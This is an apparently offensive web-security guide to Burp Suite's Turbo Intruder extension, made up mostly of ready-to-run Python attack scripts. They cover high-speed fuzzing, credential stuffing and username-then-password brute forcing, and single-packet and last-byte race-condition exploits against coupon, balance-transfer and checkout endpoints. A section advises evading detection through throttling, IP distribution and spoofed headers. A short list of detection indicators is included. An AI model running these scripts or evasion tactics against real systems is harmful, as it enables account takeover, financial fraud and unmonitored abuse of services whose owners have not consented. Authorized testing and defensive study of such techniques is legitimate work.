# Turbo Intruder and High-Speed Fuzzing

> **OWASP Mapping:** N/A — Tooling
> **OWASP Top 10:** N/A
> **CWE:** N/A
> **Detection Risk:** High
> **Impact Risk:** Medium

---

## Strategic Overview

Turbo Intruder is a Burp Suite extension that sends HTTP requests at extreme speed -- exceeding 30,000 requests per second in optimal conditions. Unlike standard Burp Intruder, which is throttled in Community Edition and moderately fast in Professional, Turbo Intruder uses a custom HTTP stack and Python scripting to achieve throughput limited only by network bandwidth and server capacity.

Beyond raw speed, Turbo Intruder's Python scripting enables attack patterns impossible with conventional tools: single-packet race conditions, conditional follow-up requests, synchronized multi-gate attacks, and custom response analysis. Its gate mechanism allows queuing many requests and releasing them simultaneously, which is essential for exploiting race conditions in HTTP/2 (single-packet attack) and HTTP/1.1 (last-byte synchronization).

## Technical Deep-Dive

### Why Turbo Intruder Over Regular Intruder

| Capability | Burp Intruder | Turbo Intruder |
|-----------|---------------|----------------|
| Speed | ~500 req/s (Pro) | 30,000+ req/s |
| HTTP/2 multiplexing | Standard | Single-packet attack |
| Scripting | Payload processing only | Full Python control |
| Conditional logic | None | Branch on response content |
| Synchronized release | Not possible | Gate mechanism |
| Connection control | Automatic | Manual pool/pipeline |
| Memory efficiency | Loads all results | Stream processing |

### Installation and Workflow

**Installation:**
Burp Suite > Extender > BApp Store > Turbo Intruder > Install

**Sending a Request:**
1. Capture the target request in Proxy, Repeater, or Target
2. Right-click > Extensions > Turbo Intruder > Send to Turbo Intruder
3. The request appears in the top pane with `%s` marking the injection point
4. Select or write a Python script in the bottom pane
5. Click "Attack" to begin

**Marking Injection Points:**

In the request pane, replace the value to fuzz with `%s`:

```
POST /login HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

username=admin&password=%s
```

### Python Scripting Fundamentals

Every Turbo Intruder script has two key functions:

**`queueRequests(target, wordlists)`**
Entry point called once when the attack starts. Sets up the engine, configures connections, and queues requests.

**`handleResponse(req, interesting)`**
Callback invoked for every response received. Filters and processes results.

**The `engine` Object:**

| Method | Purpose |
|--------|---------|
| `engine.queue(request, payload, gate)` | Queue a request with optional payload and gate name |
| `engine.openGate(gate_name)` | Release all requests queued behind a gate |
| `engine.complete(timeout)` | Wait for all queued requests to finish |
| `engine.start()` | Begin processing the queue |

**The `RequestEngine` Constructor:**

```python
engine = RequestEngine(
    endpoint=target.endpoint,
    concurrentConnections=5,      # TCP connections to maintain
    requestsPerConnection=100,    # Requests per connection before recycling
    pipeline=False,               # HTTP pipelining (HTTP/1.1 only)
    maxRetriesPerRequest=0,       # Retry failed requests
    engine=Engine.BURP2           # Engine.BURP2 for HTTP/2, Engine.BURP for HTTP/1.1
)
```

### Script 1: Basic Wordlist Fuzzer with Filtering

This script performs fast wordlist-based fuzzing and filters responses by status code and length.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=10,
        requestsPerConnection=100,
        pipeline=True,
        engine=Engine.BURP2
    )

    # Load wordlist
    for word in open('/path/to/wordlist.txt'):
        word = word.strip()
        if word:
            engine.queue(target.req, word)


def handleResponse(req, interesting):
    # Filter: only show non-404 responses
    if req.status != 404:
        table.add(req)

    # Alternative: filter by response length
    # if req.status == 200 and len(req.response) > 500:
    #     table.add(req)
```

**Filtering Variations:**

```python
def handleResponse(req, interesting):
    # Show only 200 responses
    if req.status == 200:
        table.add(req)

    # Show responses containing a specific string
    if b'admin' in req.response:
        table.add(req)

    # Show responses with unusual length (not matching baseline)
    if req.status == 200 and len(req.response) != 4242:
        table.add(req)

    # Show responses that took longer than 2 seconds
    if req.time > 2000:
        table.add(req)
```

### Script 2: Race Condition Tester (Single-Packet Attack)

The single-packet attack sends multiple HTTP/2 requests in a single TCP packet, achieving sub-microsecond timing between requests. This is the most reliable technique for exploiting race conditions.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2  # Required for HTTP/2
    )

    # Queue 20 identical requests behind a gate
    for i in range(20):
        engine.queue(target.req, gate='race1')

    # Open the gate: all 20 requests sent in a single packet
    engine.openGate('race1')

    # Wait for completion
    engine.complete(timeout=60)


def handleResponse(req, interesting):
    table.add(req)
```

**Practical race condition targets:**
- Coupon/discount code redemption (apply same code 20 times simultaneously)
- Account balance transfers (send $100 twenty times from a $100 balance)
- Vote/like systems (vote 20 times simultaneously)
- Invite code usage (use single-use code multiple times)

**Request template for race condition testing:**

```
POST /api/apply-coupon HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer TOKEN

{"coupon_code": "DISCOUNT50", "order_id": "%s"}
```

Then in the script, pass the same order ID each time:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2
    )

    for i in range(20):
        engine.queue(target.req, '12345', gate='race1')

    engine.openGate('race1')
    engine.complete(timeout=60)
```

### Script 3: Credential Stuffing with Pitchfork-Style

This script reads username:password pairs from a file and tests them in parallel, similar to Burp Intruder's Pitchfork mode but at much higher speed.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=10,
        requestsPerConnection=50,
        pipeline=True,
        engine=Engine.BURP2
    )

    # Request template must have two %s placeholders:
    # POST /login HTTP/1.1
    # ...
    # username=%s&password=%s

    for line in open('/path/to/credentials.txt'):
        line = line.strip()
        if ':' in line:
            username, password = line.split(':', 1)
            engine.queue(target.req, [username, password])


def handleResponse(req, interesting):
    # Successful login indicators
    if req.status == 302:  # Redirect after login
        table.add(req)
    if req.status == 200 and b'dashboard' in req.response:
        table.add(req)
    # Filter out failed logins
    if req.status == 200 and b'Invalid' not in req.response:
        table.add(req)
```

**Credentials file format (credentials.txt):**

```
admin:password123
user1:letmein
admin:admin
root:toor
test:test
```

### Script 4: Conditional Follow-Up Fuzzer

This script performs initial fuzzing and automatically sends follow-up requests when interesting responses are detected. Useful for two-stage attacks like discovering valid usernames then testing passwords.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=5,
        requestsPerConnection=100,
        pipeline=True,
        engine=Engine.BURP2
    )

    # Phase 1: discover valid usernames
    for username in open('/path/to/usernames.txt'):
        username = username.strip()
        if username:
            engine.queue(target.req, username)


def handleResponse(req, interesting):
    # Detect valid username (different response for valid vs invalid)
    if b'Invalid password' in req.response:
        # Username exists -- launch password attack
        table.add(req)

        # Extract the username from the original request
        username = req.getPayload()

        # Build a new request template for password fuzzing
        password_req = '''POST /login HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

username={}&password=%s'''.format(username)

        # Queue password attempts for this valid username
        for password in open('/path/to/passwords.txt'):
            password = password.strip()
            if password:
                engine.queue(password_req, password)

    # Detect successful login from Phase 2
    if req.status == 302 or b'Welcome' in req.response:
        table.add(req)
```

### Script 5: Multi-Gate Synchronized Attack

This script coordinates multiple attack phases using gates. Useful for complex race conditions that require setup steps before the race.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=5,
        engine=Engine.BURP2
    )

    # Phase 1: Setup requests (add items to cart)
    setup_req = '''POST /api/cart/add HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer TOKEN

{"item_id": "expensive_item", "quantity": 1}'''

    engine.queue(setup_req, gate='setup')
    engine.openGate('setup')

    # Wait for setup to complete
    import time
    time.sleep(1)

    # Phase 2: Simultaneously apply discount AND checkout
    discount_req = '''POST /api/apply-discount HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer TOKEN

{"code": "HALFOFF"}'''

    checkout_req = '''POST /api/checkout HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer TOKEN

{"payment_method": "stored_card"}'''

    # Queue both behind the same gate
    for i in range(10):
        engine.queue(discount_req, gate='race')
        engine.queue(checkout_req, gate='race')

    # Release all simultaneously
    engine.openGate('race')
    engine.complete(timeout=60)


def handleResponse(req, interesting):
    table.add(req)
```

### Last-Byte Synchronization for HTTP/1.1

When the target does not support HTTP/2, use last-byte synchronization to achieve timing precision on HTTP/1.1:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=20,  # One connection per request
        requestsPerConnection=1,
        engine=Engine.BURP  # HTTP/1.1
    )

    # Queue requests with last-byte sync
    # Engine sends all but the last byte of each request,
    # then sends all final bytes simultaneously
    for i in range(20):
        engine.queue(target.req, gate='race1')

    # The gate release triggers the last-byte sync
    engine.openGate('race1')
    engine.complete(timeout=60)


def handleResponse(req, interesting):
    table.add(req)
```

**How last-byte sync works:**
1. Open N separate TCP connections
2. Send the full request minus the final byte on each connection
3. Wait until all connections are ready
4. Send the final byte on all connections simultaneously
5. Server processes all N requests within microseconds of each other

### Connection Pooling and Pipeline Management

**HTTP Pipelining** (HTTP/1.1): sends multiple requests on a single connection without waiting for responses. Reduces connection overhead but responses must be processed in order.

```python
engine = RequestEngine(
    endpoint=target.endpoint,
    concurrentConnections=5,
    requestsPerConnection=200,
    pipeline=True,  # Enable pipelining
    engine=Engine.BURP
)
```

**Connection Pool Tuning:**

| Scenario | Connections | Requests/Conn | Pipeline |
|----------|------------|---------------|----------|
| Maximum speed | 20-50 | 1000 | True |
| Race condition | 1 (HTTP/2) or 20 (HTTP/1.1) | 1 | False |
| Rate-limited target | 3-5 | 100 | True |
| Fragile target | 1-2 | 50 | False |

### Performance Tuning

```python
# Maximum throughput configuration
engine = RequestEngine(
    endpoint=target.endpoint,
    concurrentConnections=30,
    requestsPerConnection=1000,
    pipeline=True,
    maxRetriesPerRequest=0,
    engine=Engine.BURP2
)

# Conservative configuration for fragile targets
engine = RequestEngine(
    endpoint=target.endpoint,
    concurrentConnections=2,
    requestsPerConnection=50,
    pipeline=False,
    maxRetriesPerRequest=1,
    engine=Engine.BURP
)
```

**Performance considerations:**
- Higher `concurrentConnections` = more parallel requests but more server load
- Higher `requestsPerConnection` = fewer TLS handshakes but longer-lived connections
- `pipeline=True` improves throughput significantly for HTTP/1.1
- `Engine.BURP2` uses HTTP/2 multiplexing which is generally faster
- Monitor Burp's memory usage; Turbo Intruder can exhaust heap with large result sets
- Use `table.add(req)` selectively to avoid storing millions of uninteresting results

### Debugging Turbo Intruder Scripts

Common issues and fixes:

```python
# Issue: no results appearing
# Fix: check handleResponse filter is not too strict
def handleResponse(req, interesting):
    table.add(req)  # Temporarily show all responses

# Issue: connection errors
# Fix: reduce concurrency
engine = RequestEngine(
    endpoint=target.endpoint,
    concurrentConnections=1,  # Start with 1
    engine=Engine.BURP2
)

# Issue: payloads not substituting
# Fix: ensure %s is in the request and payload is passed to engine.queue()
engine.queue(target.req, 'payload_value')  # %s replaced with payload_value
```

## Detection & Mitigation Awareness

**Detection Indicators:**
- Extremely high request rate from single IP (thousands per second)
- Many near-simultaneous identical requests (race condition testing)
- Sequential credential attempts at high speed
- Connection pool with many parallel TCP connections from same source
- HTTP/2 multiplexed streams with unusual concurrency levels

**Evasion Considerations:**
- Reduce `concurrentConnections` to lower detection profile
- Add random delays between requests (use `time.sleep()` in script)
- Distribute attacks across multiple IPs if authorized
- Use legitimate User-Agent strings and headers
- For race condition testing, the high-speed window is brief -- detection often occurs after the fact

## Cross-References

- [Race Conditions](../08-server-side-attacks/race-conditions.md) -- race condition vulnerability theory and exploitation
- [Burp Intruder](../01-burp-suite-fundamentals/intruder.md) -- standard Intruder functionality
- [Fuzzing Fundamentals](fuzzing-fundamentals.md) -- general fuzzing methodology and tool comparison
- [Parameter and Input Fuzzing](parameter-and-input-fuzzing.md) -- parameter fuzzing techniques

## References

- Turbo Intruder (https://github.com/PortSwigger/turbo-intruder)
- James Kettle, "Smashing the State Machine: The True Potential of Web Race Conditions" (https://portswigger.net/research/smashing-the-state-machine)
- James Kettle, "Turbo Intruder: Embracing the Billion-Request Attack" (https://portswigger.net/research/turbo-intruder-embracing-the-billion-request-attack)
- PortSwigger Web Security Academy: Race Conditions (https://portswigger.net/web-security/race-conditions)
